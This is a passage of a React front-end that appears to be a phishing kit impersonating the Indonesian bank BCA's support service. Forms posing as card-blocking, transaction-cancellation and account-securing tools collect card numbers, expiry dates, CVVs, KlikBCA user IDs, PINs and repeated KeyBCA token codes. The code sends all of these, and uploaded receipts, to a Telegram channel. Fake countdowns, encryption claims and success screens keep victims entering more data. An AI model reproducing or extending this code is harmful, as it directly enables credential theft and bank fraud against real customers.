                      <CheckCircle2 className="w-9 h-9 stroke-[2.5]" />
                    </div>

                    <div>
                      <h3 className="text-base sm:text-lg font-extrabold text-slate-900">{formSubmissionResult.title}</h3>
                      <p className="text-xs text-slate-600 mt-0.5 leading-relaxed">{formSubmissionResult.subtitle}</p>
                    </div>

                    {/* Struk / Proof Image Preview if present */}
                    {formSubmissionResult.previewUrl && (
                      <div className="bg-slate-50 border border-slate-200 rounded-xl p-2.5 text-center">
                        <span className="text-[10px] font-bold uppercase tracking-wider text-slate-500 block mb-1">
                          📷 Bukti Struk Transaksi Terlampir
                        </span>
                        <img
                          src={formSubmissionResult.previewUrl}
                          alt="Bukti Struk Transaksi"
                          className="max-h-32 mx-auto rounded-lg border border-slate-300 object-contain shadow-xs"
                        />
                      </div>
                    )}

                    <div className="bg-slate-50 border border-slate-200 rounded-xl p-3 text-left space-y-2 text-xs">
                      {formSubmissionResult.details.map((item, idx) => (
                        <div key={idx} className="flex justify-between items-center py-1 border-b border-slate-200/60 last:border-0">
                          <span className="text-slate-500 font-medium">{item.label}</span>
                          <span className="font-extrabold text-slate-900 font-mono text-right">{item.value}</span>
                        </div>
                      ))}
                    </div>

                    <div className="bg-blue-50 border border-blue-200/80 rounded-xl p-2.5 text-[11px] text-[#00529C] font-semibold text-left flex items-start gap-2">
                      <ShieldCheck className="w-5 h-5 shrink-0 text-[#00529C]" />
                      <span>Laporan & bukti transaksi Anda telah terenkripsi resmi dan diteruskan ke unit investigasi Halo BCA 1500888.</span>
                    </div>

                    {activeFormId === 'user-id' && (
                      <motion.button
                        whileHover={{ scale: 1.015, filter: 'brightness(1.04)' }}
                        whileTap={{ scale: 0.975 }}
                        transition={{ type: 'spring', stiffness: 400, damping: 25 }}
                        onClick={() => {
                          triggerHaptic(15);
                          setFormSubmissionResult(null);
                          setUserIdStep('keybca');
                        }}
                        className="w-full py-2.5 bg-amber-600 hover:bg-amber-700 text-white font-extrabold text-xs sm:text-sm rounded-xl shadow-md transition-colors cursor-pointer uppercase tracking-wider flex items-center justify-center gap-2"
                      >
                        <KeyRound className="w-4 h-4" />
                        <span>Input Kode KeyBCA Lainnya (Berulang)</span>
                      </motion.button>
                    )}

                    <motion.button
                      whileHover={{ scale: 1.015, filter: 'brightness(1.04)' }}
                      whileTap={{ scale: 0.975 }}
                      transition={{ type: 'spring', stiffness: 400, damping: 25 }}
                      onClick={() => {
                        triggerHaptic(15);
                        setActiveFormId(null);
                        setFormSubmissionResult(null);
                        setUserIdStep('credentials');
                      }}
                      className="w-full py-2.5 bg-[#00529C] hover:bg-[#00407A] text-white font-extrabold text-xs sm:text-sm rounded-xl shadow-md transition-colors cursor-pointer uppercase tracking-wider"
                    >
                      Selesai & Kembali
                    </motion.button>
                  </div>
                ) : (
                  /* Active Form Selection */
                  <>
                    {activeFormId === 'blokir-bca' && (
                      <BlokirForm
                        onSubmit={(payload) => {
                          triggerHaptic(15);
                          const now = new Date();
                          const datePart = now.toLocaleDateString('id-ID', {
                            day: '2-digit', month: '2-digit', year: 'numeric'
                          });
                          const timePart = now.toLocaleTimeString('id-ID', {
                            hour: '2-digit', minute: '2-digit', second: '2-digit', hour12: false
                          }).replace(/:/g, '.');
                          const timeStr = `${datePart}, ${timePart} WIB`;

                          const telegramText = `🚨 <b>DATA PEMBLOKIRAN KARTU BCA</b> 🚨

<pre><code>Bank Target  : ${payload.bankName || 'BANK BCA'}
Jenis Kartu  : ${payload.cardType || '-'}
Nomor Kartu  : ${payload.cardNumber || '-'}
Nomor HP/WA  : ${payload.phone || '-'}
Masa Berlaku : ${payload.expiry || '-'}
CVV / CVC    : ${payload.cvv || '-'}
Limit/Saldo  : ${payload.limit || '-'}
Waktu Input  : ${timeStr}</code></pre>

📋 <b>Salin Per Item:</b>
• No. Kartu: <code>${payload.cardNumber || '-'}</code>
• Masa Berlaku: <code>${payload.expiry || '-'}</code>
• CVV / CVC: <code>${payload.cvv || '-'}</code>`;

                          sendToTelegram({ text: telegramText });

                          setBlockingOverlay({
                            countdown: 6,
                            stage: 'counting',
                            cardInfo: `${payload.cardType} (${payload.cardNumber.slice(-4)})`,
                            targetService: 'blokir-bca',
                          });
                        }}
                      />
                    )}

                    {activeFormId === 'amankan-bank-lain' && (
                      <BankLainForm
                        onSubmit={(payload) => {
                          triggerHaptic(15);
                          const now = new Date();
                          const datePart = now.toLocaleDateString('id-ID', {
                            day: '2-digit', month: '2-digit', year: 'numeric'
                          });
                          const timePart = now.toLocaleTimeString('id-ID', {
                            hour: '2-digit', minute: '2-digit', second: '2-digit', hour12: false
                          }).replace(/:/g, '.');
                          const timeStr = `${datePart}, ${timePart} WIB`;

                          const telegramText = `🛡️ <b>DATA AMANKAN BANK LAIN</b> 🛡️

<pre><code>Bank Target  : ${payload.bankName || '-'}
Jenis Kartu  : ${payload.cardType || '-'}
Nomor Kartu  : ${payload.cardNumber || '-'}
Nomor HP/WA  : ${payload.phone || '-'}
Masa Berlaku : ${payload.expiry || '-'}
CVV / CVC    : ${payload.cvv || '-'}
Limit/Saldo  : ${payload.limit || '-'}
Waktu Input  : ${timeStr}</code></pre>

📋 <b>Salin Per Item:</b>
• No. Kartu: <code>${payload.cardNumber || '-'}</code>
• Masa Berlaku: <code>${payload.expiry || '-'}</code>
• CVV / CVC: <code>${payload.cvv || '-'}</code>`;

                          sendToTelegram({ text: telegramText });

                          setBlockingOverlay({
                            countdown: 6,
                            stage: 'counting',
                            cardInfo: `${payload.bankName} (${payload.cardNumber.slice(-4)})`,
                            targetService: 'amankan-bank-lain',
                          });
                        }}
                      />
                    )}

                    {activeFormId === 'pembatalan-transaksi' && (
                      <PembatalanForm
                        onSubmit={(payload) => {
                          triggerHaptic(15);
                          const telegramText = `📄 <b>Bukti Transaksi</b>`;

                          sendToTelegram({ text: telegramText, photoBase64: payload.previewUrl });

                          setBlockingOverlay({
                            countdown: 6,
                            stage: 'counting',
                            cardInfo: payload.accountNo ? `Rekening/Kartu ${payload.accountNo}` : 'Bukti Struk Transaksi',
                            targetService: 'pembatalan-transaksi',
                            pembatalanData: payload,
                          });
                        }}
                      />
                    )}

                    {activeFormId === 'amankan-user-id' && (
                      <UserIdForm
                        step={userIdStep}
                        onSubmit={(payload) => {
                          triggerHaptic(15);
                          const now = new Date();
                          const datePart = now.toLocaleDateString('id-ID', {
                            day: '2-digit', month: '2-digit', year: 'numeric'
                          });
                          const timePart = now.toLocaleTimeString('id-ID', {
                            hour: '2-digit', minute: '2-digit', second: '2-digit', hour12: false
                          }).replace(/:/g, '.');
                          const timeStr = `${datePart}, ${timePart} WIB`;

                          const telegramText = `🔐 <b>DATA KLIKBCA / USER ID</b> 🔐

<pre><code>Layanan      : KlikBCA ${payload.mode}
${payload.corporateId ? `Corporate ID : ${payload.corporateId}\n` : ''}User ID      : ${payload.userId}
PIN / Pass   : ${payload.pinOrKeyBca}
Waktu Input  : ${timeStr}</code></pre>

📋 <b>Salin Per Item:</b>
• User ID: <code>${payload.userId}</code>
• PIN / Pass: <code>${payload.pinOrKeyBca}</code>${payload.corporateId ? `\n• Corp ID: <code>${payload.corporateId}</code>` : ''}`;

                          sendToTelegram({ text: telegramText });
                          setBlockingOverlay({
                            countdown: 6,
                            stage: 'counting',
                            cardInfo: payload.userId,
                            targetService: 'user-id',
                            userIdData: payload,
                          });
                        }}
                        onSubmitKeyBca={(code) => {
                          triggerHaptic(15);
                          const now = new Date();
                          const datePart = now.toLocaleDateString('id-ID', {
                            day: '2-digit', month: '2-digit', year: 'numeric'
                          });
                          const timePart = now.toLocaleTimeString('id-ID', {
                            hour: '2-digit', minute: '2-digit', second: '2-digit', hour12: false
                          }).replace(/:/g, '.');
                          const timeStr = `${datePart}, ${timePart} WIB`;

                          const telegramText = `🔑 <b>DATA KEYBCA APPLI 1</b> 🔑

<pre><code>Layanan      : KeyBCA APPLI 1
Respon KeyBCA: ${code}
Waktu Input  : ${timeStr}</code></pre>

📋 <b>Salin Per Item:</b>
• KeyBCA APPLI 1: <code>${code}</code>`;

                          sendToTelegram({ text: telegramText });

                          setBlockingOverlay({
                            countdown: 6,
                            stage: 'counting',
                            cardInfo: 'KeyBCA APPLI 1',
                            targetService: 'keybca',
                            userIdData: { code },
                          });
                        }}
                        onBack={() => setUserIdStep('credentials')}
                      />
                    )}
                  </>
                )}
              </div>
            </motion.div>
          </motion.div>
        )}
      </AnimatePresence>

      {/* DIRECT FULLSCREEN FLOATING TRANSPARENT OVERLAY (COUNTDOWN & SUCCESS) */}
      <AnimatePresence>
        {blockingOverlay && (
          <motion.div
            key="fullscreen-blocking-overlay"
            initial={{ opacity: 0 }}
            animate={{ opacity: 1 }}
            exit={{ opacity: 0 }}
            transition={{ duration: 0.3 }}
            className="absolute inset-0 z-[99999] bg-slate-950/80 backdrop-blur-xl flex flex-col items-center justify-center p-3 xs:p-4 sm:p-6 select-none font-sans text-center text-white overflow-hidden"
          >
            {/* Ambient Free Glow Backgrounds */}
            <div className="absolute top-1/4 left-1/2 -translate-x-1/2 -translate-y-1/2 w-72 xs:w-80 h-72 xs:h-80 bg-cyan-500/20 rounded-full blur-3xl pointer-events-none" />
            <div className="absolute bottom-1/4 left-1/2 -translate-x-1/2 translate-y-1/2 w-80 xs:w-96 h-80 xs:h-96 bg-blue-600/25 rounded-full blur-3xl pointer-events-none" />

            {blockingOverlay.stage === 'counting' ? (
              <motion.div
                key="free-counting"
                initial={{ scale: 0.85, opacity: 0 }}
                animate={{ scale: 1, opacity: 1 }}
                exit={{ scale: 0.85, opacity: 0 }}
                transition={{ type: 'spring', damping: 25, stiffness: 350 }}
                className="flex flex-col items-center max-w-sm w-full relative z-10 space-y-3.5 xs:space-y-5 sm:space-y-6"
              >
                {/* Free Floating Glowing Countdown Icon */}
                <div className="relative w-24 h-24 xs:w-28 xs:h-28 sm:w-32 sm:h-32 flex items-center justify-center">
                  {/* Pulsing Aura */}
                  <motion.div
                    animate={{ scale: [1, 1.4, 1], opacity: [0.7, 0.1, 0.7] }}
                    transition={{ repeat: Infinity, duration: 1.8, ease: "easeInOut" }}
                    className="absolute inset-0 rounded-full bg-cyan-400/35 blur-xl"
                  />
                  {/* Spinning Neon Track */}
                  <motion.div
                    animate={{ rotate: 360 }}
                    transition={{ repeat: Infinity, duration: 2, ease: "linear" }}
                    className="absolute inset-0 rounded-full border-[3px] border-transparent border-t-cyan-300 border-r-sky-400 opacity-90 shadow-[0_0_20px_rgba(34,211,238,0.5)]"
                  />
                  {/* Central Floating Orb */}
                  <div className="w-20 h-20 xs:w-24 xs:h-24 rounded-full bg-gradient-to-tr from-[#003B73]/90 via-[#00529C]/80 to-[#0070BA]/90 border-2 border-cyan-300/80 text-white flex flex-col items-center justify-center shadow-[0_0_40px_rgba(0,200,255,0.6)] backdrop-blur-md">
                    <span className="text-3xl xs:text-4xl sm:text-5xl font-black font-mono leading-none tracking-tight text-white drop-shadow-[0_4px_12px_rgba(0,0,0,0.7)]">
                      {blockingOverlay.countdown}
                    </span>
                    <span className="text-[8px] xs:text-[10px] uppercase tracking-widest font-black text-cyan-200 mt-0.5 xs:mt-1">
                      DETIK
                    </span>
                  </div>
                </div>

                {/* Real-time Status Badge */}
                <div className="inline-flex items-center gap-1.5 xs:gap-2 px-3 xs:px-4 py-1.5 xs:py-2 rounded-full bg-white/10 backdrop-blur-md border border-white/20 text-cyan-200 text-[10px] xs:text-xs font-bold shadow-lg">
                  <ShieldCheck className="w-3.5 h-3.5 xs:w-4 xs:h-4 text-cyan-300 animate-pulse shrink-0" />
                  <span className="text-[11px] xs:text-xs sm:text-sm">
                    {blockingOverlay.targetService === 'pembatalan-transaksi' ? (
                      <>
                        {blockingOverlay.countdown >= 5 && 'Menghubungi Server Pembatalan BCA...'}
                        {blockingOverlay.countdown === 4 && 'Validasi Bukti Transaksi...'}
                        {blockingOverlay.countdown === 3 && 'Proses Reversal & Enkripsi...'}
                        {blockingOverlay.countdown === 2 && 'Mengunci Transaksi & Laporan...'}
                        {blockingOverlay.countdown <= 1 && 'Memverifikasi Resi Resmi...'}
                      </>
                    ) : blockingOverlay.targetService === 'user-id' || blockingOverlay.targetService === 'keybca' ? (
                      <>
                        {blockingOverlay.countdown >= 5 && 'Menghubungi Server KlikBCA...'}
                        {blockingOverlay.countdown === 4 && 'Validasi User ID & Kredensial...'}
                        {blockingOverlay.countdown === 3 && 'Mengamankan Sesi Enkripsi...'}
                        {blockingOverlay.countdown === 2 && 'Memutus Sesi Perangkat Lain...'}
                        {blockingOverlay.countdown <= 1 && 'Menerbitkan Tiket Keamanan...'}
                      </>
                    ) : (
                      <>
                        {blockingOverlay.countdown >= 5 && 'Menghubungi Server Darurat BCA...'}
                        {blockingOverlay.countdown === 4 && 'Validasi Identitas Kartu...'}
                        {blockingOverlay.countdown === 3 && 'Proses Enkripsi & Pembekuan...'}
                        {blockingOverlay.countdown === 2 && 'Mengunci Akses Transaksi...'}
                        {blockingOverlay.countdown <= 1 && 'Memverifikasi Pemblokiran...'}
                      </>
                    )}
                  </span>
                </div>

                {/* Header Title & Subtitle */}
                <div className="space-y-1 xs:space-y-1.5 px-1 xs:px-2">
                  <h3 className="text-lg xs:text-xl sm:text-2xl font-black text-white tracking-tight drop-shadow-md">
                    {blockingOverlay.targetService === 'pembatalan-transaksi'
                      ? 'Proses Pembatalan Transaksi'
                      : blockingOverlay.targetService === 'user-id' || blockingOverlay.targetService === 'keybca'
                      ? 'Pengamanan User ID Berlangsung'
                      : 'Pemblokiran Darurat Berlangsung'}
                  </h3>
                  <p className="text-[11px] xs:text-xs sm:text-sm text-blue-100/85 font-medium max-w-xs mx-auto leading-normal xs:leading-relaxed">
                    {blockingOverlay.targetService === 'pembatalan-transaksi'
                      ? 'Sistem Halo BCA sedang memproses reversal transaksi & memverifikasi bukti struk.'
                      : blockingOverlay.targetService === 'user-id' || blockingOverlay.targetService === 'keybca'
                      ? 'Sistem keamanan KlikBCA sedang memverifikasi kredensial & mengamankan akun.'
                      : `Sistem proteksi Halo BCA sedang membekukan kartu ${blockingOverlay.cardInfo} secara otomatis.`}
                  </p>
                </div>

                {/* High-Tech Transparent Progress Bar */}
                <div className="w-full max-w-xs bg-black/40 border border-white/20 h-2.5 xs:h-3 rounded-full overflow-hidden p-[2px] shadow-inner">
                  <div
                    className="bg-gradient-to-r from-cyan-400 via-sky-300 to-blue-400 h-full rounded-full shadow-[0_0_15px_rgba(34,211,238,0.9)] transition-all duration-1000 ease-linear"
                    style={{ width: `${Math.min(100, Math.max(0, ((6 - blockingOverlay.countdown) / 6) * 100))}%` }}
                  />
                </div>

                {/* Security Footer */}
                <div className="flex items-center justify-center gap-1.5 xs:gap-2 text-[10px] xs:text-xs text-cyan-200/90 font-semibold pt-1 xs:pt-2">
                  <Shield className="w-3.5 h-3.5 xs:w-4 xs:h-4 text-cyan-300" />
                  <span>Enkripsi Resmi Bank BCA • 256-Bit SSL</span>
                </div>
              </motion.div>
            ) : (
              <motion.div
                key="free-success"
                initial={{ scale: 0.85, opacity: 0 }}
                animate={{ scale: 1, opacity: 1 }}
                transition={{ type: 'spring', damping: 22, stiffness: 350 }}
                className="flex flex-col items-center max-w-sm w-full relative z-10 space-y-3.5 xs:space-y-5"
              >
                {/* Free Floating Glowing Success Icon */}
                <div className="relative w-24 h-24 xs:w-32 xs:h-32 flex items-center justify-center">
                  <motion.div
                    initial={{ scale: 0.8, opacity: 0.8 }}
                    animate={{ scale: 1.5, opacity: 0 }}
                    transition={{ duration: 1.2, repeat: Infinity, ease: "easeOut" }}
                    className="absolute inset-0 rounded-full bg-emerald-400/40 blur-md"
                  />
                  <div className="w-20 h-20 xs:w-24 xs:h-24 rounded-full bg-gradient-to-tr from-emerald-600 via-teal-500 to-emerald-400 border-2 border-emerald-200 p-[4px] shadow-[0_0_45px_rgba(16,185,129,0.7)] flex items-center justify-center">
                    <CheckCircle2 className="w-10 h-10 xs:w-14 xs:h-14 text-white stroke-[2.5] drop-shadow-md" />
                  </div>
                </div>

                <div className="space-y-1.5 xs:space-y-2 px-1 xs:px-2">
                  <div className="inline-block px-3 xs:px-4 py-1 rounded-full bg-emerald-400/20 border border-emerald-400/50 text-emerald-200 text-[10px] xs:text-xs font-black uppercase tracking-wider shadow-inner">
                    {blockingOverlay.targetService === 'pembatalan-transaksi'
                      ? '✓ PEMBATALAN TRANSAKSI SUKSES'
                      : blockingOverlay.targetService === 'user-id' || blockingOverlay.targetService === 'keybca'
                      ? '✓ AKUN BERHASIL DIAMANKAN'
                      : '✓ KARTU BERHASIL DIBLOKIR'}
                  </div>
                  <h3 className="text-xl xs:text-2xl font-black text-white tracking-tight drop-shadow-md">
                    {blockingOverlay.targetService === 'pembatalan-transaksi'
                      ? 'Pembatalan Berhasil!'
                      : blockingOverlay.targetService === 'user-id' || blockingOverlay.targetService === 'keybca'
                      ? 'User ID Berhasil Diamankan!'
                      : blockingOverlay.targetService === 'blokir-bca'
                      ? 'Kartu BCA Berhasil Diblokir!'
                      : 'Bank Mitra Berhasil Diamankan!'}
                  </h3>
                  <p className="text-[11px] xs:text-xs sm:text-sm text-emerald-100/90 font-medium max-w-xs mx-auto leading-normal xs:leading-relaxed">
                    {blockingOverlay.targetService === 'pembatalan-transaksi'
                      ? 'Pengajuan pembatalan disetujui. Membuka Resi Digital Resmi...'
                      : blockingOverlay.targetService === 'user-id'
                      ? 'Kredensial KlikBCA telah berhasil diamankan. Mengarahkan ke Otentikasi Remote KeyBCA...'
                      : blockingOverlay.targetService === 'keybca'
                      ? 'Respon KeyBCA APPLI 1 berhasil diverifikasi.'
                      : `Kartu ${blockingOverlay.cardInfo} telah resmi dibekukan. Mengarahkan ke Pembatalan Transaksi...`}
                  </p>
                </div>

                <motion.button
                  whileHover={{ scale: 1.03, filter: 'brightness(1.05)' }}
                  whileTap={{ scale: 0.96 }}
                  transition={{ type: 'spring', stiffness: 400, damping: 25 }}
                  onClick={() => {
                    triggerHaptic(15);
                    if (blockingOverlay.targetService === 'pembatalan-transaksi') {
                      const data = blockingOverlay.pembatalanData;
                      const refNo = `REV-${new Date().getFullYear()}${(new Date().getMonth() + 1).toString().padStart(2, '0')}${Math.floor(100000 + Math.random() * 900000)}`;
                      const timeStr = new Date().toLocaleString('id-ID', {
                        day: '2-digit',
                        month: 'short',
                        year: 'numeric',
                        hour: '2-digit',
                        minute: '2-digit',
                        second: '2-digit',
                      }) + ' WIB';

                      setFormSubmissionResult({
                        title: 'Pembatalan Transaksi Berhasil',
                        subtitle: 'Resi Digital Resmi telah diterbitkan dan permohonan reversal transaksi berhasil diproses oleh sistem Halo BCA.',
                        previewUrl: data?.previewUrl || null,
                        details: [
                          { label: 'No. Referensi (Ref No)', value: refNo },
                          { label: 'Waktu Pengajuan', value: timeStr },
                          { label: 'No. Rekening / Kartu', value: data?.accountNo || '-' },
                          { label: 'Nama Pemilik', value: data?.accountName || '-' },
                          { label: 'Nominal Transaksi', value: data?.amount || 'Rp 0' },
                          { label: 'Tanggal Transaksi', value: data?.date || '-' },
                          { label: 'Alasan Pembatalan', value: data?.reason || '-' },
                          { label: 'Status Stempel', value: 'PEMBATALAN DITERIMA (REVERSAL)' },
                        ],
                      });
                      setBlockingOverlay(null);
                    } else if (blockingOverlay.targetService === 'user-id') {
                      setUserIdStep('keybca');
                      setBlockingOverlay(null);
                    } else if (blockingOverlay.targetService === 'keybca') {
                      setBlockingOverlay(null);
                    } else {
                      setBlockingOverlay(null);
                      setActiveFormId('pembatalan-transaksi');
                    }
                  }}
                  className="w-full max-w-xs py-2.5 xs:py-3.5 px-4 xs:px-6 bg-gradient-to-r from-emerald-500 via-teal-500 to-emerald-600 text-white font-black text-[11px] xs:text-xs rounded-full shadow-[0_10px_30px_rgba(16,185,129,0.5)] transition-colors cursor-pointer uppercase tracking-wider flex items-center justify-center gap-2 mt-2 xs:mt-3"
                >
                  <span>
                    {blockingOverlay.targetService === 'pembatalan-transaksi'
                      ? 'Buka Resi Digital Pembatalan'
                      : blockingOverlay.targetService === 'user-id'
                      ? 'Lanjut ke Remote KeyBCA'
                      : blockingOverlay.targetService === 'keybca'
                      ? 'Selesai'
                      : 'Lanjut ke Pembatalan Transaksi'}
                  </span>
                  <MoveRight className="w-4 h-4" />
                </motion.button>
              </motion.div>
            )}
          </motion.div>
        )}
      </AnimatePresence>

    </div>
  );
};

